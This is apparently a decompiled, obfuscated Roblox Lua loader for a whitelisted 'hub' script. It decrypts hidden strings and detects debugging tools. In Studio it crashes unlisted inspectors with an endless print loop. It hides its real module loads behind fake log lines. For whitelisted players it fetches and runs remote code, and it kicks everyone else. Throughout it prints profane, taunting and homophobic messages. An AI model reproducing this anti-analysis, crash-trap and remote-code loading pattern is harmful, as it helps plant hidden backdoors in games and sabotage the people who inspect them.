
if yTKMmbfXXyVKdEd then
    local v1 = ({...})[1]
    local u2 = 0

    yTKMmbfXXyVKdEd(function(p3)
        u2 = p3
    end)

    local u4 = type
    local _sub = string.sub
    local _foreach = table.foreach
    local _char = string.char
    local _ = string.byte
    local u8 = u2
    local u9 = {}

    for v10 = 0, 255 do
        local v11 = v10
        local v12 = _char(v11)

        u9[v11] = v12
        u9[v12] = v11
    end

    local function u18(p13)
        if u4(p13) ~= 'table' then
            if u4(p13) == 'string' and (#p13 > 1 and _sub(p13, 1, 1) == '\u{fffd}') then
                local v14 = ''

                for v15 = 2, #p13 do
                    v14 = v14 .. u9[(u9[_sub(p13, v15, v15)] + u8) % 256]
                end

                return v14
            end
        else
            _foreach(p13, function(p16, p17)
                p13[p16] = u18(p17)
            end)
        end

        return p13
    end

    return u18(v1)
else
    tostring = dEdKVyXXfbmMKTy[1]
    print = dEdKVyXXfbmMKTy[2]
    MoonSec_StringsHiddenAttr = true

    local u19 = YJzjIRgvcFUZVDsoTpdfxfwzGEM_Lknp
    local u20 = {}
    local v21 = 'Nu/27.eCL459sl:O'
    local u22 = {}
    local u23 = {}

    for v24 = 0, 255 do
        local v25 = v24

        u20[v25] = string.char(v25)
        u20[u20[v25] ] = v25
    end
    for v26 = 1, 16 do
        local v27 = v26

        u22[v27 - 1] = v21:sub(v27, v27)
        u22[v21:sub(v27, v27)] = v27 - 1
    end

    local function u42(p28, p29, p30, p31, p32)
        if u23[p28] then
            return u23[p28]
        end

        local v33 = u19[p29]
        local v34 = #v33 - p32
        local v35 = 0
        local v36 = ''
        local v37 = -1
        local v38 = 0
        local v39 = 1

        while true do
            local v40 = v35 % p30

            if v40 == 0 then
                v38 = u22[v33:sub(v39, v39)] * 16
            end
            if v40 == 1 then
                v38 = v38 + u22[v33:sub(v39, v39)]
            end
            if v40 == 2 then
                v37 = v37 + 1

                local v41 = v37 % #p31 + 1

                v36 = v36 .. u20[(v38 + u20[p31:sub(v41, v41)]) % 256]
            end
            if v39 == v34 then
                u23[p28] = v36

                return v36
            end

            v35 = v35 + 1
            v39 = v39 + 1
        end
    end

    if _pgLUrqdgESxS == 'hi logger, hyd? just buy or trade instead of cracking -cringe_accalt' then
        if getgc then
            DUWhkPvjpCHY()

            return
        elseif debug.getconstants then
            DUWhkPvjpCHY()

            return
        elseif islclosure then
            DUWhkPvjpCHY()
        else
            local u43 = u42('\u{238}\u{fffd}\u{fffd}', 1, 8, '\\\u{fffd}[b\u{fffd}\u{fffd}\6S\u{fffd}\u{fffd}\19\u{fffd}3', 54)
            local _R = u42('\3\u{fffd}\u{fffd}R', 2, 6, '\u{fffd}?\u{fffd}\19\u{fffd}8\\\u{fffd}\30\u{fffd}F\u{fffd}\1t3\u{fffd}?', 59)
            local _o = u42('\u{fffd}\u{fffd}o\u{fffd}', 3, 4, '\1\u{6b6}#Qf0\20\u{fffd}\u{fffd}O\u{fffd}\u{fffd}#\u{fffd}q\u{fffd}', 10)
            local u46 = getfenv
            local u47 = {
                u42('\u{fffd}\0197\u{fffd}', 4, 3, '\u{fffd}4\u{fffd}JJJ+jq~\u{fffd}B', 44),
                u42('@$\u{fffd}\6', 5, 7, '"X\u{fffd}@q\u{fffd}a\'\u{fffd}\u{4a4}\u{fffd}|\u{fffd}\u{fffd}\u{fffd}\b', 34),
                (u42('\u{fffd}\u{fffd}xk', 6, 3, 'H\u{fffd}C}n\30\1(\u{fffd}\u{fffd}d\4\u{fffd}\u{fffd}\u{fffd}\u{fffd}=\u{fffd}', 45)),
            }
            local u48 = {
                (u42('\b\1\u{fffd}\u{fffd}', 7, 7, '\u{fffd}\u{fffd}^\u{fffd}\u{5b6}\u{fffd}', 17)),
            }
            local u49 = u46()[_R][_o]
            local u50 = 0

            local function u51()
                DUWhkPvjpCHY()
            end

            pcall(function()
                local v52, v53, v54 = pairs(u48)

                while true do
                    local u55

                    v54, u55 = v52(v53, v54)

                    if v54 == nil then
                        break
                    end

                    table.foreach(u47, function(_, p56)
                        if u46()[p56] == u46()[u55] then
                            u51()
                        end
                    end)

                    local v57, v58, v59, v60 = u49(u46()[u55], 'als')

                    if v57 ~= 0 or v58 == false then
                        u51()
                    end
                    if v59 >= 0 then
                        u51()
                    end
                    if v60 ~= u43 then
                        u51()
                    end

                    local u61 = false
                    local v62 = {
                        __tostring = function()
                            u61 = true

                            return 589181337
                        end,
                    }
                    local u63 = setmetatable({}, v62)

                    pcall(function()
                        u46()[u55](u63)
                    end)

                    if u61 then
                        u51()
                    end

                    table.foreach(u47, function(_, p64)
                        local u65 = u46()[p64]
                        local u66 = false

                        u46()[p64] = function(...)
                            u66 = true

                            return u65(...)
                        end

                        if u66 then
                            u51()
                        end

                        u46()[p64] = u65
                    end)

                    u50 = u50 + 1
                end
            end)

            if u50 == #u48 then
                local _RunService = game:GetService('RunService')
                local _Players = game:GetService('Players')
                local _LogService = game:GetService('LogService')
                local _Debris = game:GetService('Debris')
                local _HttpService = game:GetService('HttpService')

                if _RunService:IsStudio() then
                    local v72, v73, v74 = pairs(_Players:GetPlayers())
                    local v75 = {
                        2225517360,
                        549097836,
                        3150960499,
                        2439643462,
                        3947767698,
                    }
                    local v76 = 0

                    while true do
                        local v77, v78 = v72(v73, v74)

                        if v77 == nil then
                            break
                        end

                        v74 = v77

                        if table.find(v75, v78.UserId) then
                            v76 = v76 + 1
                        end
                    end

                    if v76 == 0 then
                        Instance.new('Message', workspace).Text = "Next time, don't try this again. - cringe_accalt"

                        task.wait(2)

                        while true do
                            for _ = 1, math.huge do
                                print(('you gay?'):rep(69696))
                            end
                        end
                    end
                    if v76 == 0 then
                        Instance.new('Message', workspace).Text = "Next time, don't try this again. - cringe_accalt"

                        task.wait(2)

                        while true do
                            for _ = 1, math.huge do
                                print(('you gay?'):rep(69696))
                            end
                        end
                    end
                end

                local u79 = nil
                local u80 = ''

                function generateformat()
                    local v81 = 240

                    u79 = math.random(1, 999999999)

                    local u82 = nil

                    u82 = _LogService.MessageOut:Connect(function(p83, p84)
                        if p84 == Enum.MessageType.MessageOutput and p83:match('Requiring asset %d+%.') then
                            local _d = p83:match('Requiring asset %d+%.'):match('%d+')

                            if _d and (tonumber(_d) ~= nil and tonumber(_d) == u79) then
                                u82:Disconnect()

                                u80 = p83:gsub(tostring(u79), function(_)
                                    return '%s'
                                end)
                            end
                        end
                    end)

                    task.spawn(function()
                        pcall(function()
                            require(u79)
                        end)
                    end)

                    repeat
                        task.wait(0.016666666666666666)

                        v81 = v81 + 1
                    until v81 >= 300 or u80 ~= ''

                    if u80 == '' then
                        task.wait()
                        generateformat()
                    end
                end

                generateformat()

                local u86 = nil
                local u87 = nil

                function fakereq()
                    local v88 = u80:format(Random.new():NextInteger(11850000000, 12100000000))

                    print(v88)
                end
                function notify(p89, p90, p91, p92, p93)
                    local _LocalScript = script:FindFirstChildOfClass('LocalScript')

                    if not _LocalScript then
                        return nil
                    end

                    local v95 = _LocalScript:Clone()

                    v95:SetAttribute('Title', p90)
                    v95:SetAttribute('Text', p91)
                    v95:SetAttribute('Duration', p92)
                    v95:SetAttribute('Button1', p93)

                    v95.Parent = p89:FindFirstChildOfClass('PlayerGui') or (p89:FindFirstChildOfClass('Backpack') or Instance.new('Backpack', p89))
                end
                function checkwl(p96)
                    local v97 = tonumber(p96) and true or nil
                    local v98 = next
                    local v99, v100 = _Players:GetPlayers()
                    local v101 = nil
                    local u102

                    while true do
                        v100, u102 = v98(v99, v100)

                        if v100 == nil then
                            u102 = v101

                            break
                        end
                        if u102.Name == p96 then
                            break
                        end
                    end

                    if u102 == nil then
                        if v97 and _Players:GetPlayerByUserId(tonumber(p96)) then
                            u102 = _Players:GetPlayerByUserId(tonumber(p96))
                        end
                        if u102 == nil then
                            warn('Player not found.')

                            return false
                        end
                    end

                    local u103 = 0
                    local _UserId = u102.UserId

                    notify(u102, "user's hub v3", 'Checking for whitelist..', 2)

                    if table.find(u87, u102.UserId) then
                        u103 = u103 + 2368297.3628702783
                    end
                    if table.find(u86, u102.UserId) then
                        u103 = u103 + 2743
                    end
                    if u102:IsFriendsWith(549097836) or u102:IsFriendsWith(3150960499) then
                        u103 = u103 + 2697
                    end
                    if u103 == 0 then
                        local function u107()
                            local v105, v106 = pcall(function()
                                return game:GetService('MarketplaceService'):UserOwnsGamePassAsync(_UserId, 110495842)
                            end)

                            if v105 and v106 ~= nil then
                                if v106 == true then
                                    u103 = u103 + 2821
                                end
                            else
                                u107()
                            end
                        end

                        u107()
                    end
                    if u103 >= 2696.238607298673 then
                        if _RunService:IsStudio() and (u103 <= 2212121.238657298 or not table.find(u87, _UserId)) then
                            u102:Kick("Fuck off, you're not whitelisted.")
                            _Debris:AddItem(u102, 0)
                            pcall(function()
                                u102:Destroy()
                            end)

                            return nil
                        end

                        notify(u102, "user's hub v3", "You're whitelisted! Loading script..", 2.6, 'ok')

                        local v108, v109 = pcall(function()
                            require(11851193315)(u102.Name, u42('m\25Q\u{fffd}', 8, 6, '7\u{fffd}\u{fffd}\u{fffd}#dU', 12), (u42('\127\16\u{fffd}\u{fffd}', 9, 6, '\u{fffd}D\u{fffd}o\u{fffd}\u{fffd}\u{7ce}d\u{fffd}_\u{fffd},\u{fffd}F\u{fffd}\15', 27)))
                        end)

                        if v108 then
                            return true
                        end
                        if not v108 then
                            warn('Failed to run: ' .. v109)
                            notify(u102, "user's hub v3", 'Script failed to run (An error occurred)', 2.6, 'bruh')

                            return false
                        end
                    else
                        notify(u102, "user's hub v3", 'No script for u skid', math.huge, 'fuck off')
                        u102:Kick("Fuck off, you're not whitelisted.")
                        _Debris:AddItem(u102, 0)
                        pcall(function()
                            u102:Destroy()
                        end)
                    end
                end

                local v110 = _HttpService
                local v111 = _HttpService.GenerateGUID(v110, false)
                local u112 = false
                local u113 = table.freeze({
                    Get = function(...)
                        return loadcall(...)
                    end,
                    WhitelistUser = function(_)
                        warn('Lmao a skid fell for it')

                        return nil
                    end,
                    Hash = v111,
                })

                function loadcall(...)
                    local v114 = 11177245029

                    if require(v114).Hash ~= u113.Hash then
                        warn('Please run the official module created by qiqi_idkyes (Module ID: 11177245029)')

                        return nil
                    end

                    local u115 = math.random(363, 543)
                    local u116 = math.random(69, u115 - 147)
                    local u117 = math.random(19, u115)

                    local function u118()
                        u117 = math.random(19, u115)

                        if u117 == u116 then
                            task.wait()
                            u118()
                        end
                    end

                    if u117 == u116 then
                        u118()
                    end
                    if require(v114).Hash ~= u113.Hash then
                        warn('Please run the official module created by qiqi_idkyes (Module ID: 11177245029)')

                        return nil
                    end
                    if u112 == false then
                        if require(v114).Hash ~= u113.Hash then
                            warn('Please run the official module created by qiqi_idkyes (Module ID: 11177245029)')

                            return nil
                        end

                        local v119 = u117
                        local v120 = u116

                        for v121 = 1, u115 do
                            fakereq()

                            if v121 == v120 then
                                task.spawn(function()
                                    pcall(function()
                                        local v122 = _HttpService
                                        local v123 = _HttpService

                                        require(11851193315)(v122:GenerateGUID(false), v123:GenerateGUID(false), 'im a skid!')
                                    end)
                                end)
                            elseif v121 == v119 then
                                task.spawn(function()
                                    pcall(function()
                                        local _imaskidlol = require(12004165975)('im a skid lol')
                                        local _wl1 = _imaskidlol.wl1

                                        u87 = _imaskidlol.wl2
                                        u86 = _wl1
                                    end)
                                end)
                            end
                        end
                    end

                    u112 = true

                    if u86 == nil or u87 == nil then
                        repeat
                            task.wait()
                        until u86 ~= nil and u87 ~= nil
                    end
                    if require(v114).Hash == u113.Hash then
                        return checkwl(...)
                    end

                    warn('Please run the official module created by qiqi_idkyes (Module ID: 11177245029)')

                    return nil
                end

                script:FindFirstChildOfClass('BindableFunction').OnInvoke = function()
                    return u113
                end
            end
        end
    else
        return
    end
end
